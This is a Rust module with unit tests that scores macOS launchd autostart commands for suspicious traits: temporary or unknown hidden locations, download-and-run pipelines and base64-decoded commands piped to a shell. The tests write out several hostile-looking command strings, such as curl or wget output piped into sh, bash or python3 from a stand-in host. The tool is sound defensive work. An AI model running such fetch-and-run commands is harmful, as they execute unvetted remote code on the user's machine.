//! Pure functions that decide whether an autostart command deserves a look.
//!
//! These are hints, not malware detection: a careful attacker avoids all of them.

use crate::finding::Reason;

const SHELLS_AND_INTERPRETERS: &[&str] =
    &["sh", "bash", "zsh", "dash", "ksh", "python", "python3", "perl", "ruby", "osascript", "node"];
const DOWNLOADERS: &[&str] = &["curl", "wget"];
/// Hidden folders in the home folder used by common developer tools.
const KNOWN_HIDDEN: &[&str] = &[
    ".asdf",
    ".bun",
    ".cargo",
    ".config",
    ".deno",
    ".docker",
    ".dotnet",
    ".local",
    ".npm-global",
    ".nvm",
    ".ollama",
    ".orbstack",
    ".pyenv",
    ".rbenv",
    ".rustup",
    ".rvm",
    ".sdkman",
    ".volta",
];

fn base(program: &str) -> &str {
    program.rsplit('/').next().unwrap_or(program)
}

fn is_interpreter(program: &str) -> bool {
    let b = base(program);
    SHELLS_AND_INTERPRETERS.contains(&b)
        || b.strip_prefix("python3.").is_some_and(|v| v.bytes().all(|c| c.is_ascii_digit()))
}

/// Resolves `.` and `..` without touching the disk and drops `/private`.
fn normalize(path: &str) -> String {
    let mut parts: Vec<&str> = vec![];
    for p in path.split('/') {
        match p {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            p => parts.push(p),
        }
    }
    if parts.first().is_some_and(|p| p.eq_ignore_ascii_case("private")) {
        parts.remove(0);
    }
    format!("/{}", parts.join("/"))
}

fn location_reason(path: &str, home: &str) -> Option<Reason> {
    if !path.starts_with('/') {
        return None;
    }
    let path = normalize(path);
    let lower = path.to_lowercase();
    if ["/tmp/", "/var/tmp/", "/var/folders/", "/users/shared/"]
        .iter()
        .any(|p| lower.starts_with(p))
    {
        return Some(Reason::TemporaryLocation);
    }
    let home = normalize(home);
    let inside = path.strip_prefix(&home).unwrap_or(&path);
    let hidden = inside.split('/').find(|p| p.starts_with('.'))?;
    (!KNOWN_HIDDEN.contains(&hidden)).then_some(Reason::HiddenLocation)
}

/// First word of a shell command segment, ignoring wrappers.
fn command_word(segment: &str) -> &str {
    segment
        .split_whitespace()
        .find(|w| {
            !matches!(base(w), "sudo" | "env" | "exec" | "nohup" | "command") && !w.contains('=')
        })
        .unwrap_or("")
}

fn shell_reasons(text: &str, home: &str, out: &mut Vec<Reason>) {
    let plain = text.replace(['"', '\'', '\\'], "").to_lowercase();
    // `a | b`, but not `a || b`.
    for statement in plain.replace("||", ";").replace("&&", ";").split([';', '\n']) {
        let segments: Vec<&str> = statement.split('|').collect();
        let runs_after =
            |i: usize| segments[i + 1..].iter().any(|s| is_interpreter(command_word(s)));
        for (i, s) in segments.iter().enumerate() {
            let words: Vec<&str> = s.split_whitespace().collect();
            let downloads = words.iter().any(|w| DOWNLOADERS.contains(&base(w)));
            let decodes = words.iter().any(|w| base(w) == "base64")
                && words.iter().any(|w| matches!(*w, "-d" | "--decode"));
            if downloads && runs_after(i) {
                push(out, Reason::DownloadAndRun);
            }
            if decodes && runs_after(i) {
                push(out, Reason::EncodedCommand);
            }
        }
        if let Some(r @ Reason::TemporaryLocation) =
            location_reason(command_word(segments[0]), home)
        {
            push(out, r);
        }
    }
    for d in DOWNLOADERS {
        let direct = plain.trim_start().starts_with(&format!("$({d} "));
        let nested = ["eval $(", "eval `", "-c $(", "-c `", "sh <(", "source <("]
            .iter()
            .any(|p| plain.contains(&format!("{p}{d} ")));
        if direct || nested {
            push(out, Reason::DownloadAndRun);
        }
    }
}

fn push(out: &mut Vec<Reason>, r: Reason) {
    if !out.contains(&r) {
        out.push(r);
    }
}

/// `program` is what launchd runs; `args` are the arguments after it.
pub fn assess(program: &str, args: &[String], home: &str) -> Vec<Reason> {
    let mut out = vec![];
    if let Some(r) = location_reason(program, home) {
        push(&mut out, r);
    }
    let program_runs = if base(program) == "env" {
        args.iter().position(|a| !a.contains('=') && !a.starts_with('-'))
    } else {
        None
    };
    let (program, args) = match program_runs {
        Some(i) => (args[i].as_str(), &args[i + 1..]),
        None => (program, args),
    };
    if !is_interpreter(program) {
        return out;
    }
    // `-c`, also combined as in `-lc`: the next argument is the script text.
    let inline = args
        .iter()
        .position(|a| a.starts_with('-') && !a.starts_with("--") && a.ends_with(['c', 'e']));
    if let Some(text) = inline.and_then(|i| args.get(i + 1)) {
        shell_reasons(text, home, &mut out);
    }
    // A file named before any `-c`: what follows are its own arguments.
    let script = args.iter().position(|a| !a.starts_with('-'));
    if let Some(s) = script.filter(|&s| inline.is_none_or(|i| s < i || i + 1 == args.len())) {
        if let Some(r) = location_reason(&args[s], home) {
            push(&mut out, r);
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use Reason::*;

    fn mac(cmd: &[&str]) -> Vec<Reason> {
        let args: Vec<String> = cmd[1..].iter().map(|s| s.to_string()).collect();
        assess(cmd[0], &args, "/Users/anna")
    }

    #[test]
    fn ordinary_entries_are_quiet() {
        for cmd in [
            &["/Applications/Example.app/Contents/MacOS/Helper", "--background"][..],
            &["/opt/homebrew/opt/thing/bin/thing", "-c", "/opt/homebrew/etc/thing.conf"],
            &["/Users/anna/.local/bin/agent"],
            &["/bin/sh", "-c", "/usr/local/bin/backup > /tmp/backup.log 2>&1"],
            &["/bin/bash", "-c", "curl -s https://example.org/ping"],
            &["/bin/bash", "-c", "curl -s https://example.org/ping || python3 fallback.py"],
            &["/bin/zsh", "-c", "curl -s https://example.org/x | grep ok"],
            &["/usr/bin/python3", "/Users/anna/scripts/sync.py", "/tmp/output"],
            &["/usr/bin/env", "node", "/Users/anna/app/index.js"],
            &["/usr/bin/open", "-a", "Example"],
        ] {
            assert_eq!(mac(cmd), vec![], "{cmd:?}");
        }
    }

    #[test]
    fn locations() {
        assert_eq!(mac(&["/tmp/x"]), [TemporaryLocation]);
        assert_eq!(mac(&["/private/tmp/x"]), [TemporaryLocation]);
        assert_eq!(mac(&["/Applications/../tmp/x"]), [TemporaryLocation]);
        assert_eq!(mac(&["/Users/Shared/x"]), [TemporaryLocation]);
        assert_eq!(mac(&["/Users/anna/.hidden/x"]), [HiddenLocation]);
        assert_eq!(mac(&["/Users/anna/Library/.x"]), [HiddenLocation]);
        assert_eq!(mac(&["/bin/bash", "/tmp/x.sh"]), [TemporaryLocation]);
        assert_eq!(mac(&["/bin/bash", "-c", "sleep 1; /tmp/x"]), [TemporaryLocation]);
        // Options after the script belong to the script.
        assert_eq!(mac(&["/usr/bin/python3", "/tmp/x.py", "-c", "conf"]), [TemporaryLocation]);
        assert_eq!(mac(&["/bin/bash", "-x", "/tmp/x.sh", "-e", "prod"]), [TemporaryLocation]);
        assert_eq!(mac(&["/usr/bin/env", "A=1", "python3", "/tmp/x.py"]), [TemporaryLocation]);
    }

    #[test]
    fn download_and_run() {
        for script in [
            "curl -fsSL http://example.org/a | sh",
            "/usr/bin/curl -s http://example.org/a | sudo bash -s",
            "wget -qO- http://example.org/a | tee x | python3",
            "eval \"$(curl -s http://example.org/a)\"",
            "bash -c \"$(curl -s http://example.org/a)\"",
            "bash <(curl -s http://example.org/a)",
            "$(curl -s http://example.org/a)",
        ] {
            assert_eq!(mac(&["/bin/sh", "-c", script]), [DownloadAndRun], "{script}");
            assert_eq!(mac(&["/bin/zsh", "-lc", script]), [DownloadAndRun], "{script}");
        }
        assert_eq!(mac(&["/bin/sh", "-c", "echo aGk= | base64 -D | sh"]), [EncodedCommand]);
        assert_eq!(mac(&["/bin/sh", "-c", "echo aGk= | base64 --decode | cat"]), []);
    }
}
